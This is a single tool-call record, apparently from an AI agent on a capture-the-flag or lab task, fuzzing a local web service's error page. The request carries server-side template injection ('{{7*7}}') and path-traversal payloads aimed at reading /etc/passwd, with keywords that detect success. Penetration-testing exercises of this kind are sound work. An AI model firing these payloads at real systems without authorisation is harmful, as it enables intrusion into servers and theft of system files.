# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_tool_name":"do_http_request","directly_call_tool_params":{"concurrent":3,"fuzztag":true,"headers":{"Cookie":"session=eyJ1c2VyX2lkIjoxfQ.aw10zQ.n_0k-waIJORKlXSdcrERBOUhfY4; HttpOnly; Path=/"},"keyword":"root|49|flag|Internal Server Error|TemplateNotFound","max-requests":4,"query":{"error_message":"test","error_type":"{{params(t)}}"},"url":"http://127.0.0.1:32820/error","variables":{"t":["not_implemented.html","{{7*7}}","../../../../etc/passwd","not_implemented"]}},"identifier":"error_type_payloads"}
```

